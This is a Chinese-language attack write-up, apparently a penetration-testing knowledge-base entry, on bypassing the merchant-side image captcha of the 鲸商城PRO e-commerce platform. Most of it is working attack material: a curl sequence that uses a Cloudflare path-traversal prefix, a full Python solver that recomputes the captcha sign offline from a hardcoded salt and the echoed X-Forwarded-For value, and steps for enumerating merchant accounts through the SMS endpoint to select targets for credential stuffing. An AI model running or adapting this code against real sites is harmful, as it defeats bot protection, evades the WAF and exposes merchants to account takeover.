# 鲸商城PRO /merchantApi 图形验证码离线自算绕过（sign = md5(md5(code+ip)+"JING")）

## 0. 结论

商户端 `/merchantApi/common/` 的人机验证门禁完全可自动化：

- `captchaStart` 下发 `img_url(key=A)` / `check_url(key=B)`，并把**客户端送来的 `X-Forwarded-For` 原样回显**为 `data.ip`；
- `captchaCheck` 的 `sign = md5( md5(code + ip) + "JING" )`，`JING` 是前端硬编码盐，**不含任何服务端秘密**；
- 图片是 4 字符 DejaVu Bold 系随机旋转图，模板匹配一次命中；
- 校验通过返回一次性 `ticket`，在**同一会话**内可过 `/merchantApi/sms/send` 的人机验证；
- 于是 `sms/send` 的业务回显（如「用户不存在」）可被程序化读取，按 email/mobile 枚举商户账号存在性成为可能（约 2–3s/条）。

影响边界：只绕过人机验证、支撑可编程枚举，不直接越权。与 KB `jingmallpro-shopapi-order-list-captcha-ticket-crossshop-idor`（id 631，/shopApi 侧同一 sign 公式）同机理，本条是 merchantApi 侧首次实测。

## 1. 前置条件

- 目标为鲸商城PRO / 同类 ThinkPHP 8 商城，`/merchantApi/common/` 免登录动作可达；零 Cookie / 零 Token。
- 执行机：`python3` + `numpy` + `Pillow`，系统字体 `/usr/share/fonts/truetype/dejavu/DejaVuSans*Bold*.ttf`。
- Cloudflare 后：`curl --noproxy '*'`；必要时用 `/.well-known/..%2findex.php/` 前缀旁路；**不要**用 `urllib/requests` 直打（TLS 指纹会被 CF 403），一律 `subprocess` 调 curl。
- 请求间隔 ≥1.5s（稳妥 3.5s），否则 CF 1015。

## 2. 接口与语义

| 接口 | 作用 | 关键返回 |
|---|---|---|
| `POST /merchantApi/common/captchaStart` | 初始化验证码会话 | `data.img_url?key=A`、`data.check_url?key=B`、`data.ip`（= 客户端 XFF） |
| `GET  /merchantApi/common/captchaImg.html?key=A` | 取图（同 jar） | `image/png`，4 字符（实测约 1.5KB） |
| `POST /merchantApi/common/captchaCheck.html?key=B` | 提交 `{code, sign}` | `{"code":1,"msg":"success","data":{"ticket":"..."}}` |
| `POST /merchantApi/sms/send` | 消费 ticket 进入业务层 | 通过后返回业务文案（如 `{"code":0,"msg":"用户不存在"}`）；未通过返回 `{"code":0,"msg":"人机验证失败！"}` |

## 3. 最小手工复现（curl，CF 旁路前缀）

```bash
T=https://<TARGET>
P='/.well-known/..%2findex.php'      # CF 后；无 CF 用空前缀，直接 /merchantApi/...
J=jar.txt; rm -f $J
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

# 1) 初始化（XFF 任填，会被回显成 data.ip）
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $T/merchant/" -H 'X-Forwarded-For: 203.0.113.77' \
  -X POST -d '{}' "$T$P/merchantApi/common/captchaStart"
# => {"code":1,"data":{"img_url":"...?key=A","check_url":"...?key=B","ip":"203.0.113.77"}}

# 2) 同会话取图
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H "Referer: $T/merchant/" "$T$P/merchantApi/common/captchaImg.html?key=A" -o cap.png
# 期望 1500~1700B PNG；0 字节 = 没带 Cookie

# 3) 解出 4 码（见 §4 脚本），用回显的 ip 算 sign
IP=203.0.113.77
CODE=fX53
SIGN=$(python3 -c "import hashlib;m=lambda s:hashlib.md5(s.encode()).hexdigest();print(m(m('$CODE'+'$IP')+'JING'))")
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $T/merchant/" \
  -X POST -d "{\"code\":\"$CODE\",\"sign\":\"$SIGN\"}" \
  "$T$P/merchantApi/common/captchaCheck.html?key=B"
# => {"code":1,"msg":"success","data":{"ticket":"<TICKET>"}}

# 4) 同一会话消费 ticket（event=forget 找回密码场景）
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H "Referer: $T/merchant/" \
  -X POST -d '{"event":"forget","ticket":"<TICKET>","email":"probe@example.com"}' \
  "$T$P/merchantApi/sms/send"
# 通过 = {"code":0,"msg":"用户不存在"}（或其它业务文案）
# 对照：空 jar 同 ticket => {"code":0,"msg":"人机验证失败！"}
```

## 4. 自动解题脚本

依赖：`pip install pillow numpy`。模板 = 5 种 DejaVu Bold × 62 字符 × 11 个旋转角（-30°~30°，步长 6°），归一化 44×44，Dice 系数 + ±2px 平移；每槽取 top-4 做笛卡尔积按总分降序提交（同一 key 可无限试错，通常第 1 个就中）。

```python
# -*- coding: utf-8 -*-
"""鲸商城PRO /merchantApi captcha autosolve
用法: TARGET=https://host python3 merchantapi_captcha_solver.py <jarfile> <outprefix> <max_combos>
输出: stdout {"code":..., "ticket":..., "info":{...}}；落盘 <prefix>_start.json / <prefix>.png / <prefix>_tries.json
"""
import json, hashlib, string, sys, time, os, subprocess, itertools
import numpy as np
from PIL import Image, ImageDraw, ImageFont

BASE = os.environ.get('TARGET', 'https://<TARGET>').rstrip('/')
PREFIX = os.environ.get('PREFIX', '/.well-known/..%2findex.php')   # 无 CF 设 PREFIX=''
UA = os.environ.get('ARTEX_UA', 'Mozilla/5.0')
FONTS = ['/usr/share/fonts/truetype/dejavu/' + f for f in [
    'DejaVuSans-Bold.ttf', 'DejaVuSansCondensed-Bold.ttf', 'DejaVuSansMono-Bold.ttf',
    'DejaVuSans-BoldOblique.ttf', 'DejaVuSansMono-BoldOblique.ttf']]
CHARS = string.digits + string.ascii_letters
ANGLES = list(range(-30, 31, 6))
H = 24; CAN = 44; SH = 2


def norm(m, H=H, CAN=CAN):
    im = Image.fromarray((m * 255).astype(np.uint8))
    w = max(1, int(round(m.shape[1] * H / m.shape[0])))
    if w > CAN - 2:
        im = im.resize((CAN - 2, H), Image.LANCZOS)
    else:
        im = im.resize((w, H), Image.LANCZOS)
    arr = (np.asarray(im) > 110).astype(np.float32)
    out = np.zeros((CAN, CAN), np.float32)
    hh, ww = arr.shape
    y = (CAN - hh) // 2; x = (CAN - ww) // 2
    out[y:y + hh, x:x + ww] = arr
    return out


def render(fp, ch, ang):
    f = ImageFont.truetype(fp, 48)
    img = Image.new('L', (160, 160), 0); d = ImageDraw.Draw(img)
    d.text((50, 50), ch, fill=255, font=f)
    if ang:
        img = img.rotate(ang, expand=False, resample=Image.BICUBIC)
    a = np.asarray(img) > 110
    ys, xs = np.where(a)
    if len(ys) == 0:
        return None
    a = a[ys.min():ys.max() + 1, xs.min():xs.max() + 1]
    return norm(a)


def build_templates():
    T = []; meta = []
    for fp in FONTS:
        for ch in CHARS:
            for ang in ANGLES:
                v = render(fp, ch, ang)
                if v is None:
                    continue
                T.append(v.ravel()); meta.append((ch, os.path.basename(fp), ang))
    return np.array(T), meta


def glyphs_of(fn, thr=400, minpx=12):
    """深色像素(RGB 和 < thr)做连通域，返回按 x0 排序的组件"""
    from collections import deque
    im = Image.open(fn).convert('RGB'); a = np.asarray(im).astype(int); h, w, _ = a.shape
    s = a.sum(axis=2)
    mask = (s < thr)
    lab = np.zeros((h, w), int); cur = 0; comps = []
    for y in range(h):
        for x in range(w):
            if mask[y, x] and lab[y, x] == 0:
                cur += 1; q = deque([(y, x)]); lab[y, x] = cur; pix = []
                while q:
                    cy, cx = q.popleft(); pix.append((cy, cx))
                    for dy in (-1, 0, 1):
                        for dx in (-1, 0, 1):
                            ny, nx = cy + dy, cx + dx
                            if 0 <= ny < h and 0 <= nx < w and mask[ny, nx] and lab[ny, nx] == 0:
                                lab[ny, nx] = cur; q.append((ny, nx))
                ys = [p[0] for p in pix]; xs = [p[1] for p in pix]
                if len(pix) >= minpx:
                    comps.append(dict(x0=min(xs), y0=min(ys), x1=max(xs), y1=max(ys), sz=len(pix), cid=cur))
    comps.sort(key=lambda c: c['x0'])
    for c in comps:
        c['mask'] = (lab[c['y0']:c['y1'] + 1, c['x0']:c['x1'] + 1] == c['cid'])
    return comps


class Client:
    def __init__(self, jar):
        self.jar = os.path.abspath(jar)
        if os.path.exists(self.jar):
            os.remove(self.jar)

    def req(self, url, data=None, method=None, timeout=25):
        args = ['curl', '-s', '-k', '--noproxy', '*', '-m', str(timeout),
                '-b', self.jar, '-c', self.jar,
                '-H', 'User-Agent: ' + UA, '-H', 'X-Requested-With: XMLHttpRequest',
                '-H', 'Referer: ' + BASE + '/merchant/']
        if data is not None:
            args += ['-X', method or 'POST', '-H', 'Content-Type: application/json', '-d', json.dumps(data)]
        elif method:
            args += ['-X', method]
        args.append(url)
        p = subprocess.run(args, capture_output=True)
        return p.returncode, p.stdout


def md5(s):
    return hashlib.md5(s.encode()).hexdigest()


def solve(jar, outprefix, max_combos=200, topn=4):
    T, meta = build_templates()
    Tn = np.sum(T, axis=1)
    sys.stderr.write("templates:%s\n" % (T.shape,)); sys.stderr.flush()

    def solve_glyph(flat):
        g = flat; gs = g.sum()
        best = np.zeros(len(T), np.float32)
        Tr = T.reshape(-1, CAN, CAN)
        for dy in range(-SH, SH + 1):
            for dx in range(-SH, SH + 1):
                Ts = np.roll(Tr, shift=(dy, dx), axis=(1, 2)).reshape(len(T), -1)
                inter = Ts @ g
                dice = 2 * inter / (Tn + gs + 1e-6)
                best = np.maximum(best, dice)
        per = {}
        for i, sc in enumerate(best):
            ch = meta[i][0]
            if ch not in per or sc > per[ch][0]:
                per[ch] = (float(sc), meta[i][1], meta[i][2])
        return sorted(per.items(), key=lambda kv: -kv[1][0])

    c = Client(jar)
    st, b = c.req(BASE + PREFIX + '/merchantApi/common/captchaStart', {"code": ""})
    j = json.loads(b); d = j['data']
    imgk = d['img_url'].split('key=')[1]; chkk = d['check_url'].split('key=')[1]; ip = d['ip']
    sys.stderr.write("start: %s\n" % json.dumps(d, ensure_ascii=False)); sys.stderr.flush()
    open(f'{outprefix}_start.json', 'w').write(json.dumps(d))
    st, b = c.req(BASE + PREFIX + f'/merchantApi/common/captchaImg.html?key={imgk}')
    open(f'{outprefix}.png', 'wb').write(b)
    sys.stderr.write("img bytes %d\n" % len(b)); sys.stderr.flush()
    if len(b) < 100:
        return None, None, {"err": "img_empty", "start": d}
    gs = [g for g in glyphs_of(f'{outprefix}.png') if (g['x1'] - g['x0'] + 1) >= 2 and (g['y1'] - g['y0'] + 1) >= 8]
    slots = [[] for _ in range(4)]
    for g in gs:
        cx = (g['x0'] + g['x1']) / 2
        s = 0 if cx < 60 else 1 if cx < 95 else 2 if cx < 130 else 3
        slots[s].append(g)
    cands = []
    for si, sl in enumerate(slots):
        if not sl:
            cands.append([]); continue
        # 同槽位合并所有连通域（i/j 的点是独立组件）
        x0 = min(g['x0'] for g in sl); y0 = min(g['y0'] for g in sl)
        x1 = max(g['x1'] for g in sl); y1 = max(g['y1'] for g in sl)
        canvas = np.zeros((y1 - y0 + 1, x1 - x0 + 1), bool)
        for g in sl:
            m = g['mask']
            oy = g['y0'] - y0; ox = g['x0'] - x0
            canvas[oy:oy + m.shape[0], ox:ox + m.shape[1]] |= m
        r = solve_glyph(norm(canvas).ravel())
        cands.append(r[:topn])
        sys.stderr.write("slot%d top: %s\n" % (si, [(ch, round(v[0], 3)) for ch, v in r[:topn]])); sys.stderr.flush()
    combos = []
    for comb in itertools.product(*[range(len(x)) if x else [0] for x in cands]):
        s = ""; sc = 0.0; ok = True
        for si, idx in enumerate(comb):
            if not cands[si]:
                ok = False; break
            s += cands[si][idx][0]; sc += cands[si][idx][1][0]
        if ok:
            combos.append((sc, s))
    combos.sort(reverse=True)
    seen = set(); ordered = []
    for sc, s in combos:
        if s in seen:
            continue
        seen.add(s); ordered.append((sc, s))
    sys.stderr.write("candidates:%d first10:%s\n" % (len(ordered), [s for _, s in ordered[:10]])); sys.stderr.flush()
    reslog = []
    for sc, s in ordered[:max_combos]:
        sign = md5(md5(s + ip) + "JING")
        st, b = c.req(BASE + PREFIX + f'/merchantApi/common/captchaCheck.html?key={chkk}', {"code": s, "sign": sign})
        txt = b.decode('utf-8', 'replace')
        reslog.append({"code": s, "sc": round(sc, 3), "resp": txt[:300]})
        sys.stderr.write("TRY %-6s sc=%.2f -> %s\n" % (s, sc, txt[:200])); sys.stderr.flush()
        try:
            jj = json.loads(txt)
        except Exception:
            jj = None
        if jj and jj.get('code') == 1:
            open(f'{outprefix}_tries.json', 'w').write(json.dumps(reslog, ensure_ascii=False, indent=1))
            return s, jj['data']['ticket'], {"start": d, "imgk": imgk, "chkk": chkk, "ip": ip}
        time.sleep(1.5)
    open(f'{outprefix}_tries.json', 'w').write(json.dumps(reslog, ensure_ascii=False, indent=1))
    return None, None, {"err": "nosuccess", "start": d}


if __name__ == '__main__':
    jar = sys.argv[1] if len(sys.argv) > 1 else 'auto.jar'
    pre = sys.argv[2] if len(sys.argv) > 2 else 'auto'
    mx = int(sys.argv[3]) if len(sys.argv) > 3 else 200
    code, ticket, info = solve(jar, pre, mx)
    print(json.dumps({"code": code, "ticket": ticket, "info": info}, ensure_ascii=False))
```

## 5. 判据与反误判

| 观察 | 判读 |
|---|---|
| `captchaCheck` → `{"code":1,"msg":"success","data":{"ticket":...}}` | 验证码链路打通 |
| 同一 key 连错多次后仍可提交 | 无锁定 ⇒ 可自动化 |
| 同 jar `sms/send` 由「人机验证失败！」变成业务文案（如「用户不存在」） | ticket 真实生效，人机验证被绕过成立 |
| 空 jar 同 ticket → 「人机验证失败！」 | ticket 绑会话（符合预期，不是绕过失败） |
| 重放已消费 ticket → 同样「人机验证失败！」 | ticket 一次性 ⇒ 每轮重解 |
| `sms/send` 恒返回「人机验证失败！」且换新 ticket 也一样 | 该 `event`/字段组合不走此 ticket，换 `event`（如 register）重试 |

## 6. 影响

- 商户端找回密码/注册等链路的人机验证形同虚设；
- `sms/send` 的业务回显可被程序化读取 → 按 email/mobile 判定商户账号是否存在，支撑后续口令喷洒/撞库的目标筛选；
- 不直接造成越权或数据读取，定级 low。

## 7. 关联

- KB id 631 `jingmallpro-shopapi-order-list-captcha-ticket-crossshop-idor`：/shopApi 侧同一 `sign` 公式与同一解法，但消费方是 `/shopApi/Order/list`，影响是跨店订单 IDOR；本条是 merchantApi 侧。
- KB id 611：`/merchantApi/user/forget` 按 username 的存在性 oracle（无需验证码）；本条补齐 email/mobile 维度的可编程判定。